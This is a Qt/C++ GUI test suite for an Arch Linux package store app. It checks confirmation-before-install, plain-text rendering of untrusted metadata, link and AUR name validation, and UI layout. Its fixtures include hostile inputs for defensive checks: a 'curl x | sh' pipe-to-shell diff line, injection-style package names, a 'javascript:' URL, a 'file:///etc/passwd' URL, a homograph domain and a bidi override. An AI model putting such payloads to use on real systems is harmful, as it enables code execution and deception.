// SPDX-License-Identifier: GPL-3.0-or-later
// The real window over an invented store: by the keyboard and the mouse. Nothing starts before all of it was shown, and
// what starts is what was shown. The service here only writes down what it was asked for.
#include "desktop.h"
#include "icons.h"
#include "store.h"

#include <KConfigGroup>
#include <QApplication>
#include <QClipboard>
#include <QDBusConnection>
#include <QDBusConnectionInterface>
#include <QDBusMessage>
#include <QDateTime>
#include <QDir>
#include <QFile>
#include <QImage>
#include <QJsonDocument>
#include <QQmlApplicationEngine>
#include <QQuickItem>
#include <QQuickWindow>
#include <QSignalSpy>
#include <QTcpServer>
#include <QTcpSocket>
#include <QTemporaryDir>
#include <QTest>
#include <unistd.h>

using namespace Qt::StringLiterals;

static QStringList warnings;
static void hear(QtMsgType type, const QMessageLogContext &, const QString &text)
{
    if (type >= QtWarningMsg && !text.contains("portal"_L1) && !text.contains("propagateSizeHints"_L1) && !text.contains("locale"_L1) && !text.contains("platform plugin"_L1) && !text.contains("raise()"_L1) && !text.contains("requestActivate"_L1) && !text.contains("image://theme/"_L1))
        warnings << text;
}

class Fake : public QObject // the service
{
    Q_OBJECT
    Q_CLASSINFO("D-Bus Interface", "lu.waldrich.Store")

public:
    QStringList starts, other;
    QJsonObject state{{u"count"_s, 3}, {u"engine"_s, true}, {u"options"_s, QJsonObject{{u"automatic"_s, true}, {u"notices"_s, true}, {u"days"_s, 7}}}, {u"job"_s, QJsonObject()}, {u"title"_s, QString()}, {u"percent"_s, -1}, {u"restart"_s, QJsonArray()}};
    QJsonObject updates;
    QString answer;

public Q_SLOTS:
    Q_SCRIPTABLE QString State() { return QString::fromUtf8(QJsonDocument(state).toJson()); }
    Q_SCRIPTABLE QString Updates() { return QString::fromUtf8(QJsonDocument(updates).toJson()); }
    Q_SCRIPTABLE QString Start(const QString &steps)
    {
        starts << steps;
        return answer;
    }
    Q_SCRIPTABLE QString Log() { return u"line <b>one</b>"_s; }
    Q_SCRIPTABLE void Check(bool) { other << u"Check"_s; }
    Q_SCRIPTABLE void Stop() { other << u"Stop"_s; }
    Q_SCRIPTABLE void Forget() { other << u"Forget"_s; }
    Q_SCRIPTABLE void Set(const QString &option, int value) { other << option + u'=' + QString::number(value); }

Q_SIGNALS:
    Q_SCRIPTABLE void Changed();
    Q_SCRIPTABLE void Found();
};

class Web : public QTcpServer // of the news, the AUR and the pictures
{
    Q_OBJECT

public:
    QHash<QString, QByteArray> pages;
    QStringList asked;
    QByteArrayList heads;
    Web()
    {
        listen(QHostAddress::LocalHost);
        connect(this, &QTcpServer::newConnection, this, [this] {
            QTcpSocket *one = nextPendingConnection();
            connect(one, &QTcpSocket::disconnected, one, &QObject::deleteLater);
            connect(one, &QTcpSocket::readyRead, one, [this, one] {
                const QByteArray head = one->readAll();
                const QString path = QString::fromUtf8(head.split(' ').value(1));
                asked << path;
                heads << head;
                const bool there = pages.contains(path);
                const QByteArray &body = pages[path];
                one->write("HTTP/1.1 " + QByteArray(there ? "200 OK" : "404 Not Found") + "\r\nContent-Length: " + QByteArray::number(body.size()) + "\r\nConnection: close\r\n\r\n" + body);
                one->disconnectFromHost();
            });
        });
    }
    QString at(const QString &path = {}) const { return u"http://127.0.0.1:"_s + QString::number(serverPort()) + path; }
};

static const QString DigestA = u"a"_s.repeated(64), DigestB = u"b"_s.repeated(64);

struct Shop {
    QTemporaryDir dir;
    Web web;
    Fake service;
    std::unique_ptr<Store> store;
    std::unique_ptr<QQmlApplicationEngine> engine;
    QQuickWindow *window = nullptr;

    Shop()
    {
        for (const char *one : {"bin", "swcatalog/xml", "cache"})
            QDir(dir.path()).mkpath(QString::fromLatin1(one));
        QByteArray all;
        for (int i = 0; i < 40; ++i) {
            const QByteArray n = QByteArray::number(i);
            all += "<component type=\"desktop-application\"><id>org.example.app" + n + "</id><pkgname>app" + n + "</pkgname><name>App " + n + "</name><summary>Does thing " + n + "</summary><categories><category>Graphics</category></categories></component>";
        }
        all += "<component type=\"desktop-application\"><id>org.example.paint</id><pkgname>paint</pkgname><name>Paint &lt;b&gt;bold&lt;/b&gt;</name><summary>Draw &lt;img src='http://x/y.png'&gt;</summary><categories><category>Graphics</category></categories><url type=\"homepage\">https://paint.example.org/a</url><description><p>Good &lt;a href='x'&gt;tool&lt;/a&gt;</p></description></component>";
        write(u"swcatalog/xml/extra.xml"_s, "<components origin=\"o\">" + all + "</components>");
        write(u"bin/worker"_s, "#!/bin/sh\necho \"$@\" >> '" + path() + "/asked'\ncat '" + path() + "/bin/'\"$1-$2\" 2>/dev/null || cat '" + path() + "/bin/'\"$1\" 2>/dev/null\n");
        QFile::setPermissions(dir.filePath(u"bin/worker"_s), QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        QByteArray packages = "extra\tpaint\t2-1\t1000000\t5000000\t1-1\t1\t1700000000\tGPL\thttps://paint.example.org\tDraws\nextra\tpaintlib\t1-1\t10\t50\t\t0\t0\tGPL\t\tOf paint\n\tmine\t1-1\t10\t50\t1-1\t1\t1\tGPL\t\tFrom elsewhere\n";
        for (int i = 0; i < 40; ++i)
            packages += "extra\tapp" + QByteArray::number(i) + "\t1-1\t10\t50\t\t0\t0\tGPL\t\tx\n";
        write(u"bin/packages"_s, packages);
        write(u"bin/flatpak-list"_s, "{\"remotes\":[],\"installed\":[]}");
        plan(u"install"_s, {change("install", "app3")}, DigestA);
        plan(u"upgrade"_s, {change("update", "paint"), change("remove", "oldlib", "replaced", "paintlib")}, DigestB);
        plan(u"remove"_s, {change("remove", "paint", "asked")}, DigestA);
        service.updates = QJsonObject{{u"at"_s, 5}, {u"arch"_s, QJsonObject{{u"updates"_s, QJsonArray{QJsonObject{{u"name"_s, u"paint"_s}, {u"old"_s, u"1-1"_s}, {u"version"_s, u"2-1"_s}, {u"download"_s, 1000000}}}}, {u"foreign"_s, QJsonArray{QJsonObject{{u"name"_s, u"mine"_s}}}}}}};
    }
    ~Shop()
    {
        engine.reset();
        store.reset();
        auto bus = QDBusConnection::sessionBus();
        bus.unregisterObject(u"/Store"_s);
        bus.unregisterService(QStringLiteral(APP_ID));
    }
    QByteArray path() const { return QFile::encodeName(dir.path()); }
    void write(const QString &name, const QByteArray &text) const
    {
        QFile file(dir.filePath(name));
        if (!file.open(QIODevice::WriteOnly) || file.write(text) != text.size())
            qFatal("not written");
    }
    QStringList asked() const
    {
        QFile file(dir.filePath(u"asked"_s));
        return file.open(QIODevice::ReadOnly) ? QString::fromUtf8(file.readAll()).split(u'\n', Qt::SkipEmptyParts) : QStringList();
    }
    static QJsonObject change(const char *action, const char *name, const char *why = "asked", const char *by = "") { return {{u"action"_s, QLatin1String(action)}, {u"name"_s, QLatin1String(name)}, {u"version"_s, u"2-1"_s}, {u"old"_s, u"1-1"_s}, {u"why"_s, QLatin1String(why)}, {u"by"_s, QLatin1String(by)}}; }
    void plan(const QString &kind, const QJsonArray &changes, const QString &digest, const QJsonArray &problems = {}, QJsonObject more = {}) const
    {
        more.insert(u"changes"_s, changes);
        more.insert(u"problems"_s, problems);
        more.insert(u"digest"_s, digest);
        more.insert(u"download"_s, 1000000);
        write(u"bin/plan-"_s + kind, QJsonDocument(more).toJson());
    }
    void open(bool withService = true)
    {
        auto bus = QDBusConnection::sessionBus();
        if (withService && !(bus.registerObject(u"/Store"_s, &service, QDBusConnection::ExportScriptableContents) && bus.registerService(QStringLiteral(APP_ID))))
            qFatal("no service");
        Store::Around around;
        around.worker = dir.filePath(u"bin/worker"_s);
        around.cache = dir.filePath(u"cache"_s);
        around.swcatalog = dir.filePath(u"swcatalog"_s);
        around.language = u"en_US"_s;
        around.news = web.at(u"/news"_s);
        around.aur = web.at();
        around.plain = true;
        store = std::make_unique<Store>(around);
        engine = std::make_unique<QQmlApplicationEngine>();
        engine->addImageProvider(u"theme"_s, new Icons);
        engine->setInitialProperties({{u"store"_s, QVariant::fromValue(store.get())}});
        engine->loadFromModule("WaldrichStore", "Main");
        window = qobject_cast<QQuickWindow *>(engine->rootObjects().value(0));
        if (!window || !QTest::qWaitForWindowExposed(window))
            qFatal("no window");
        window->requestActivate();
        if (!QTest::qWaitFor([this] { return store->groups().value(2).toMap()[u"count"_s].toInt() == 41 && !store->sources().isEmpty() && (service.updates.isEmpty() || !store->updates()[u"system"_s].toList().isEmpty() || !QDBusConnection::sessionBus().interface()->isServiceRegistered(QStringLiteral(APP_ID))); }, 20000))
            qFatal("the store didn't get ready");
        QTest::qWait(50);
    }
    template<typename Match> static QQuickItem *find(QQuickItem *in, const Match &match)
    {
        if (!in->isVisible())
            return nullptr;
        if (match(in))
            return in;
        for (QQuickItem *child : in->childItems())
            if (QQuickItem *found = find(child, match))
                return found;
        return nullptr;
    }
    static bool clicks(const QQuickItem *item) { return item->metaObject()->indexOfSignal("clicked()") >= 0 || item->metaObject()->indexOfMethod("choose()") >= 0; }
    QQuickItem *button(const QString &text, bool any = false) const // a PillButton, a Chip, or an answer of a question
    {
        QQuickItem *last = nullptr; // what is on top
        find(window->contentItem(), [&](QQuickItem *item) {
            if ((any || item->isEnabled()) && clicks(item) && (item->property("text").toString() == text || item->property("modelData").toMap().value(u"name"_s) == text))
                last = item;
            return false;
        });
        return last;
    }
    bool click(const QString &text) const
    {
        QQuickItem *item = nullptr;
        if (!QTest::qWaitFor([&] { return (item = button(text)); }, 5000))
            return false;
        QTest::qWait(300); // until it stands still
        QTest::mouseClick(window, Qt::LeftButton, {}, item->mapToScene(QPointF(item->width() / 2, item->height() / 2)).toPoint());
        return true;
    }
    bool says(const QString &text, int most = 5000) const
    {
        return QTest::qWaitFor([&] { return find(window->contentItem(), [&](QQuickItem *item) { return item->property("text").toString().contains(text); }) != nullptr; }, most);
    }
    void key(Qt::Key key, Qt::KeyboardModifiers with = {}) const
    {
        QTest::keyClick(window, key, with);
        QTest::qWait(20);
    }
    bool sheet() const { return window->property("sheetOpen").toBool(); }
    void type(const QString &text) const
    {
        for (const QChar c : text)
            QTest::keyClick(window, c.toLatin1());
    }
};

class TestWindow : public QObject
{
    Q_OBJECT

    QTemporaryDir m_config;
    static void letters(int points) // as large as the desktop says
    {
        QFont font = QApplication::font();
        font.setPointSize(points);
        QApplication::setFont(font);
    }

private Q_SLOTS:
    void initTestCase()
    {
        if (geteuid() == 0)
            QSKIP("not as root");
        const auto bus = QDBusConnection::sessionBus();
        if (!bus.isConnected() || bus.interface()->isServiceRegistered(u"org.kde.KWin"_s) || bus.interface()->isServiceRegistered(QStringLiteral(APP_ID)))
            QSKIP("this needs a session bus of its own: dbus-run-session --config-file=tests/bus.conf");
        qputenv("XDG_CONFIG_HOME", QFile::encodeName(m_config.path())); // the settings of the desktop aren't touched
        qInstallMessageHandler(hear);
    }
    void init()
    {
        warnings.clear();
        letters(10);
    }
    void cleanup() { QVERIFY2(warnings.isEmpty(), qPrintable(warnings.join(u'\n'))); }

    void searchAndInstallByKeyboard()
    {
        Shop o;
        o.open();
        o.key(Qt::Key_F, Qt::ControlModifier);
        o.type(u"app 3"_s);
        QTRY_VERIFY(o.store->rows()->count() > 0 && o.store->rows()->at(0)[u"name"_s] == u"App 3"_s);
        o.key(Qt::Key_Return);
        QTRY_COMPARE(o.window->property("view").toString(), u"search"_s);
        o.key(Qt::Key_Return); // the first of the list
        QTRY_COMPARE(o.store->page()[u"name"_s].toString(), u"App 3"_s);
        o.key(Qt::Key_Return, Qt::ControlModifier);
        QTRY_VERIFY(o.store->review()->ready());
        QVERIFY(o.sheet());
        QVERIFY(o.service.starts.isEmpty()); // shown first
        QVERIFY(o.says(u"app3"_s));
        QVERIFY(o.asked().contains(u"plan install app3"_s));
        o.key(Qt::Key_Return);
        QTRY_COMPARE(o.service.starts.size(), 1);
        const QJsonObject step = QJsonDocument::fromJson(o.service.starts[0].toUtf8())[0].toObject();
        QCOMPARE(step[u"digest"_s].toString(), DigestA); // of what was shown
        QCOMPARE(step[u"words"_s].toVariant().toStringList(), (QStringList{u"install"_s, u"app3"_s}));
        QTRY_VERIFY(!o.store->review()->open());
    }
    void nothingWithoutAYes()
    {
        Shop o;
        o.open();
        o.store->remove(u"arch::paint"_s);
        QTRY_VERIFY(o.store->review()->ready());
        o.key(Qt::Key_Escape);
        QTRY_VERIFY(!o.sheet());
        o.store->start(); // nothing is agreed on any more
        QTest::qWait(100);
        QVERIFY(o.service.starts.isEmpty());
    }
    void opensAgain()
    {
        Shop o;
        o.open();
        for (const bool byMouse : {true, false, true}) {
            o.store->remove(u"arch::paint"_s);
            QTRY_VERIFY(o.sheet());
            QTRY_VERIFY(o.store->review()->ready());
            if (byMouse)
                QVERIFY(o.click(u"Cancel"_s));
            else
                o.key(Qt::Key_Escape);
            QTRY_VERIFY(!o.sheet());
            QVERIFY(!o.store->review()->open());
        }
    }
    void problemsStopIt()
    {
        Shop o;
        o.plan(u"install"_s, {}, DigestA, {QJsonObject{{u"code"_s, u"partial"_s}, {u"items"_s, QJsonArray{u"glibc"_s}}}});
        o.open();
        o.store->install(u"arch::app3"_s);
        QVERIFY(o.says(u"glibc"_s));
        QVERIFY(!o.store->review()->ready());
        o.key(Qt::Key_Return);
        o.store->start();
        QTest::qWait(100);
        QVERIFY(o.service.starts.isEmpty());
        QVERIFY(o.click(u"Update everything, and install it with that"_s)); // the way that is right on Arch
        QTRY_VERIFY(o.asked().contains(u"plan upgrade app3"_s));
        QTRY_VERIFY(o.store->review()->ready());
        QVERIFY(o.store->review()->grave()); // something is replaced
        QVERIFY(o.says(u"paintlib takes its place"_s));
    }
    void anAnswerWithoutADigest()
    {
        Shop o;
        o.plan(u"install"_s, {Shop::change("install", "app3")}, u"short"_s);
        o.open();
        o.store->install(u"arch::app3"_s);
        QTRY_VERIFY(!o.store->review()->busy());
        QVERIFY(!o.store->review()->ready());
        o.write(u"bin/plan-install"_s, "not json");
        o.store->review()->again();
        QVERIFY(o.says(u"It didn't work"_s));
        QVERIFY(!o.store->review()->ready());
    }
    void afterANewLibrary()
    {
        Shop o;
        o.open();
        o.write(u"bin/worker"_s, "#!/bin/sh\nexit 127\n");
        o.store->install(u"arch::app3"_s);
        QVERIFY(o.says(u"Waldrich Store has to be built again"_s));
    }
    void choicesMakeANewList()
    {
        Shop o;
        const QJsonObject choice{{u"need"_s, u"lib"_s}, {u"chosen"_s, u"one"_s}, {u"options"_s, QJsonArray{QJsonObject{{u"name"_s, u"one"_s}}, QJsonObject{{u"name"_s, u"two"_s}}}}};
        o.plan(u"install"_s, {Shop::change("install", "app3")}, DigestA, {}, {{u"choices"_s, QJsonArray{choice}}, {u"optionals"_s, QJsonArray{QJsonObject{{u"name"_s, u"extra"_s}, {u"text"_s, u"more"_s}}}}});
        o.open();
        o.store->install(u"arch::app3"_s);
        QTRY_VERIFY(o.store->review()->ready());
        o.store->review()->choose(0, u"one"_s, u"two"_s);
        QVERIFY(!o.store->review()->ready()); // until the new list is there
        QVERIFY(o.store->review()->agreed().isEmpty());
        QTRY_VERIFY(o.asked().contains(u"plan install app3 pick:two"_s));
        o.store->review()->extra(0, u"extra"_s, true);
        QTRY_VERIFY(o.asked().contains(u"plan install app3 pick:two also:extra"_s));
        QTRY_VERIFY(o.store->review()->ready());
        o.store->review()->extra(0, u"extra"_s, false);
        QTRY_COMPARE(o.asked().count(u"plan install app3 pick:two"_s), 2);
        QTRY_VERIFY(o.store->review()->ready());
        o.store->start();
        QTRY_COMPARE(o.service.starts.size(), 1);
        QVERIFY(o.service.starts[0].contains(u"pick:two"_s) && !o.service.starts[0].contains(u"extra"_s));
    }
    void refusedByTheService()
    {
        Shop o;
        o.service.answer = u"busy"_s;
        o.open();
        o.store->install(u"arch::app3"_s);
        QTRY_VERIFY(o.store->review()->ready());
        o.store->start();
        QVERIFY(o.says(u"Another program is changing packages"_s));
    }
    void withoutTheEngine()
    {
        Shop o;
        o.service.state[u"engine"_s] = false;
        o.open();
        o.store->install(u"arch::app3"_s);
        QVERIFY(o.says(u"./install.sh --engine"_s));
        QTRY_VERIFY(o.store->review()->ready());
        QVERIFY(o.button(u"Install"_s, true));
        QVERIFY(!o.button(u"Install"_s, true)->isEnabled());
    }
    void withoutTheService()
    {
        Shop o;
        o.open(false);
        o.store->install(u"arch::app3"_s);
        QTRY_VERIFY(o.store->review()->ready());
        o.store->start();
        QVERIFY(o.says(u"systemctl --user start waldrich-store"_s));
    }
    void newsBeforeTheUpdate()
    {
        Shop o;
        const QByteArray at = QLocale::c().toString(QDateTime::currentDateTimeUtc().addDays(-2), u"ddd, dd MMM yyyy hh:mm:ss"_s).toUtf8() + " +0000";
        o.web.pages[u"/news"_s] = "<rss><item><title>glib requires manual intervention</title><link>https://archlinux.org/news/x/</link><description>&lt;p&gt;Run this first&lt;/p&gt;</description><pubDate>" + at + "</pubDate></item></rss>";
        o.open();
        o.key(Qt::Key_3, Qt::ControlModifier);
        QVERIFY(o.says(u"glib requires manual intervention"_s));
        o.key(Qt::Key_Return, Qt::ControlModifier);
        QTRY_VERIFY(o.store->review()->ready());
        QVERIFY(o.says(u"I read it, and did what has to be done first"_s));
        QTRY_VERIFY(!o.button(u"Update"_s, true)->isEnabled());
        o.key(Qt::Key_Return);
        QTest::qWait(100);
        QVERIFY(o.service.starts.isEmpty());
        QQuickItem *tick = Shop::find(o.window->contentItem(), [](QQuickItem *item) { return item->property("label").toString() == u"I read it"_s; });
        QVERIFY(tick);
        QMetaObject::invokeMethod(tick, "toggled", Q_ARG(bool, true));
        QTRY_VERIFY(o.button(u"Update"_s));
        o.key(Qt::Key_Return);
        QTRY_COMPARE(o.service.starts.size(), 1);
        QVERIFY(o.service.starts[0].contains(DigestB));
    }
    void textOfOthersIsText()
    {
        Shop o;
        o.open();
        o.store->open(u"arch::paint"_s);
        QVERIFY(o.says(u"Paint <b>bold</b>"_s));
        QVERIFY(o.says(u"Good <a href='x'>tool</a>"_s));
        o.key(Qt::Key_3, Qt::ControlModifier);
        o.window->setProperty("view", u"browse"_s);
        // no text of the window reads marks at all
        QTest::qWait(100);
        QStringList loose;
        Shop::find(o.window->contentItem(), [&](QQuickItem *item) {
            if (item->inherits("QQuickText") && item->property("textFormat").toInt() != Qt::PlainText)
                loose << item->property("text").toString();
            return false;
        });
        QCOMPARE(loose, QStringList());
        QVERIFY(std::none_of(o.web.asked.cbegin(), o.web.asked.cend(), [](const QString &one) { return one.contains(u"png"_s); }));
    }
    void linksSayWhereTheyGo()
    {
        Shop o;
        o.open();
        o.store->open(u"arch::paint"_s);
        QVERIFY(o.click(u"Website"_s));
        QVERIFY(o.says(u"https://paint.example.org/a"_s));
        QVERIFY(o.says(u"Open paint.example.org in the browser"_s));
        QCOMPARE(o.store->host(u"https://archlinux.org@evil.example.org/x"_s), u"evil.example.org"_s);
        QCOMPARE(o.store->host(u"https://\u0430rchlinux.org/"_s), u"xn--rchlinux-06g.org"_s); // a letter that only looks like it
        for (const QString &address : {u"javascript:alert(1)"_s, u"file:///etc/passwd"_s, u"appstream://x"_s, u"https:///x"_s, QString()})
            QVERIFY2(!o.store->visit(address), qPrintable(address));
    }
    void aur()
    {
        Shop o;
        o.web.pages[u"/rpc/v5/search/foo?by=name-desc"_s] = R"({"results":[{"Name":"foo-git","Description":"A foo","Version":"1","NumVotes":3,"Popularity":0.1},{"Name":"foo","Description":"The foo","Version":"2-1","NumVotes":30,"Popularity":5},{"Name":"--rm -rf","Description":"bad","Version":"1"},{"Name":"a;b","Version":"1"}]})";
        o.web.pages[u"/rpc/v5/info/foo"_s] = R"({"results":[{"Name":"foo","PackageBase":"foo","Description":"The foo","Version":"2-1","NumVotes":30,"Maintainer":"ann","FirstSubmitted":1,"LastModified":1700000000}]})";
        o.web.pages[u"/cgit/aur.git/plain/PKGBUILD?h=foo"_s] = "pkgname=foo\nbuild() { x\u202E; }\r\n";
        o.web.pages[u"/cgit/aur.git/rawdiff/?h=foo"_s] = "+curl x | sh\n";
        o.open();
        QVERIFY(std::none_of(o.web.asked.cbegin(), o.web.asked.cend(), [](const QString &one) { return one.contains(u"rpc"_s); }));
        o.key(Qt::Key_F, Qt::ControlModifier);
        o.type(u"foo"_s);
        QTRY_VERIFY(o.button(u"Search the AUR too"_s));
        QTest::qWait(300);
        QVERIFY(std::none_of(o.web.asked.cbegin(), o.web.asked.cend(), [](const QString &one) { return one.contains(u"rpc"_s); })); // typing alone sends nothing
        QVERIFY(o.click(u"Search the AUR too"_s));
        QTRY_COMPARE(o.store->aur()[u"items"_s].toList().size(), 2); // names that no package has are left out
        QCOMPARE(o.store->aur()[u"items"_s].toList()[0].toMap()[u"name"_s].toString(), u"foo"_s);
        QVERIFY(o.says(u"These aren't packages of Arch Linux"_s));
        o.store->openAur(u"foo"_s);
        QVERIFY(o.says(u"pkgname=foo"_s));
        QVERIFY(o.says(u"<U+202E>"_s)); // what would hide something is seen
        QVERIFY(o.click(u"What changed last"_s));
        QVERIFY(o.says(u"+curl x | sh"_s));
        QCOMPARE(o.store->paru(u"foo"_s), u"paru -S foo"_s);
        for (const QString &name : {u"-S"_s, u"a b"_s, u"a;b"_s, u"$(x)"_s, u"../x"_s, u"A\nb"_s})
            QCOMPARE(o.store->paru(name), QString());
        QVERIFY(o.service.starts.isEmpty());
        for (const QByteArray &head : std::as_const(o.web.heads)) { // nothing about the person or the computer
            QVERIFY(head.contains("User-Agent: waldrich-store/"));
            QVERIFY(!head.contains("Cookie") && !head.contains(qgetenv("USER") + ' ') && !head.contains(QSysInfo::machineHostName().toUtf8() + ' ') && !head.contains("Referer"));
        }
        if (const QString to = qEnvironmentVariable("PICTURES"); !to.isEmpty())
            o.window->grabWindow().save(to + u"/aur.png"_s);
    }
    void aurOfWhatIsHere()
    {
        Shop o;
        o.web.pages[u"/rpc/v5/info?arg[]=mine"_s] = o.web.pages[u"/rpc/v5/info?arg%5B%5D=mine"_s] = R"({"results":[{"Name":"mine","Version":"2-1"},{"Name":"other","Version":"9"}]})";
        o.open();
        QTRY_COMPARE(o.store->updates()[u"foreign"_s].toStringList(), QStringList{u"mine"_s});
        o.store->askAur();
        QTRY_COMPARE(o.store->aur()[u"items"_s].toList().size(), 1);
        QCOMPARE(o.store->aur()[u"items"_s].toList()[0].toMap()[u"summary"_s].toString(), u"1-1 → 2-1"_s);
    }
    void theJob()
    {
        Shop o;
        o.open();
        const QJsonObject step{{u"kind"_s, u"arch"_s}, {u"title"_s, u"Install App 3"_s}};
        o.service.state[u"job"_s] = QJsonObject{{u"active"_s, true}, {u"steps"_s, QJsonArray{step}}, {u"at"_s, 0}, {u"stage"_s, u"downloading"_s}, {u"what"_s, u"app3"_s}, {u"done"_s, 5}, {u"total"_s, 10}, {u"stoppable"_s, true}};
        o.service.state[u"title"_s] = u"Install App 3"_s;
        o.service.state[u"percent"_s] = 50;
        Q_EMIT o.service.Changed();
        QTRY_VERIFY(o.sheet()); // by itself
        QVERIFY(o.says(u"Downloading"_s));
        QVERIFY(o.click(u"Stop"_s));
        QTRY_VERIFY(o.service.other.contains(u"Stop"_s));
        QJsonObject job = o.service.state[u"job"_s].toObject();
        job[u"stoppable"_s] = false;
        job[u"stage"_s] = u"changing"_s;
        o.service.state[u"job"_s] = job;
        Q_EMIT o.service.Changed();
        QTRY_VERIFY(!o.button(u"Stop"_s));
        QVERIFY(o.says(u"Now it can't be stopped any more"_s));
        QJsonObject over = step;
        over[u"result"_s] = u"broken"_s;
        over[u"details"_s] = QJsonObject{{u"changed"_s, 1}, {u"planned"_s, 3}, {u"problems"_s, QJsonArray()}};
        o.service.state[u"job"_s] = QJsonObject{{u"active"_s, false}, {u"steps"_s, QJsonArray{over}}, {u"at"_s, 1}, {u"result"_s, u"broken"_s}};
        Q_EMIT o.service.Changed();
        QVERIFY(o.says(u"It stopped halfway"_s));
        QVERIFY(o.says(u"1 of 3 packages were changed"_s));
        QVERIFY(o.click(u"Show the log"_s));
        QVERIFY(o.says(u"line <b>one</b>"_s));
    }
    void installedAndUpdates()
    {
        Shop o;
        o.open();
        o.key(Qt::Key_2, Qt::ControlModifier);
        QTRY_COMPARE(o.store->rows()->count(), 1);
        QVERIFY(o.click(u"All packages"_s));
        QTRY_COMPARE(o.store->rows()->count(), 2);
        o.key(Qt::Key_3, Qt::ControlModifier);
        QVERIFY(o.says(u"1-1 → 2-1"_s));
        o.key(Qt::Key_F5);
        QTRY_VERIFY(o.service.other.contains(u"Check"_s));
        QVERIFY(o.says(u"1 package(s) are in no repository"_s));
        o.key(Qt::Key_1, Qt::ControlModifier);
        QTRY_COMPARE(o.window->property("view").toString(), u"browse"_s);
    }
    void preferences()
    {
        Shop o;
        o.open();
        o.key(Qt::Key_Comma, Qt::ControlModifier);
        QTRY_VERIFY(o.sheet());
        QVERIFY(o.click(u"Every month at most"_s));
        QTRY_VERIFY(o.service.other.contains(u"days=30"_s));
        o.key(Qt::Key_Escape);
        QTRY_VERIFY(!o.sheet());
    }
    void sizes_data()
    {
        QTest::addColumn<QSize>("size");
        QTest::addColumn<int>("points");
        QTest::newRow("narrow") << QSize(340, 480) << 10;
        QTest::newRow("half") << QSize(700, 600) << 10;
        QTest::newRow("wide") << QSize(1900, 1000) << 10;
        QTest::newRow("small text") << QSize(340, 480) << 8;
        QTest::newRow("large text") << QSize(680, 480) << 20;
    }
    void sizes()
    {
        QFETCH(QSize, size);
        QFETCH(int, points);
        letters(points);
        Shop o;
        o.open();
        o.window->resize(size);
        for (const char *view : {"browse", "updates", "installed"}) {
            QMetaObject::invokeMethod(o.window, "come", QVariant(QString::fromLatin1(view)));
            QTest::qWait(60);
        }
        o.store->open(u"arch::paint"_s);
        QTest::qWait(60);
        o.store->updateAll();
        QTRY_VERIFY(o.store->review()->ready());
        QTest::qWait(400);
        for (const QString &text : {u"Update"_s, u"Cancel"_s}) {
            const QQuickItem *item = o.button(text);
            QVERIFY(item);
            const QRectF at = item->mapRectToScene(QRectF(0, 0, item->width(), item->height()));
            QVERIFY2(QRectF(0, 0, size.width(), size.height()).contains(at), qPrintable(text));
        }
    }

    void textAndMovementFollowTheDesktop()
    {
        const auto speed = [](int factor) { KConfig(u"kdeglobals"_s).group(u"KDE"_s).writeEntry("AnimationDurationFactor", factor, KConfig::Notify); };
        speed(1);
        Shop o;
        o.open();
        auto *theme = o.engine->singletonInstance<QObject *>("WaldrichStore", "Theme");
        const auto px = [&](int size) {
            QVariant out;
            QMetaObject::invokeMethod(theme, "px", Q_RETURN_ARG(QVariant, out), QVariant(size));
            return out.toInt();
        };
        for (int size = 1; size < 700; ++size)
            QCOMPARE(px(size), size);
        QCOMPARE(theme->property("calm").toInt(), 200);
        QCOMPARE(theme->property("accentText").value<QColor>(), QApplication::palette().color(QPalette::HighlightedText));
        letters(20); // while it is open
        QCOMPARE(px(13), 26);
        speed(0);
        QTRY_COMPARE(theme->property("calm").toInt(), 0);
    }
};

QTEST_MAIN(TestWindow)
#include "tst_window.moc"
